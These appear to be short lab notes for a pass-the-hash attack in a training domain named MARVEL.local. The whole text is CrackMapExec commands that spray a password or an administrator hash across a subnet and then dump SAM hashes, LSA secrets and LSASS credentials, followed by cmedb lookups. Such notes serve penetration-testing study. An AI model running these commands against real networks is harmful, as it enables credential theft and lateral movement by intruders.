## Pass the password/pass the hash

- crackmapexec smb dubnet(.0/24) -u fcastle -d MARVEL.local -p Password1
- crackmapexec smb dubnet(.0/24) -u administrator -d MARVEL.local -H hash
- crackmapexec smb dubnet(.0/24) -u administrator -d MARVEL.local -H hash --local=auth --sam
- we get sam hashes
- crackmapexec smb dubnet(.0/24) -u administrator -d MARVEL.local -H hash --local=auth --shares
- crackmapexec smb dubnet(.0/24) -u administrator -d MARVEL.local -H hash --local=auth --lsa
- crackmapexec smb dubnet(.0/24) -u administrator -d MARVEL.local -H hash --local=auth --M lsassy
- cmedb
- hosts
- creds
- 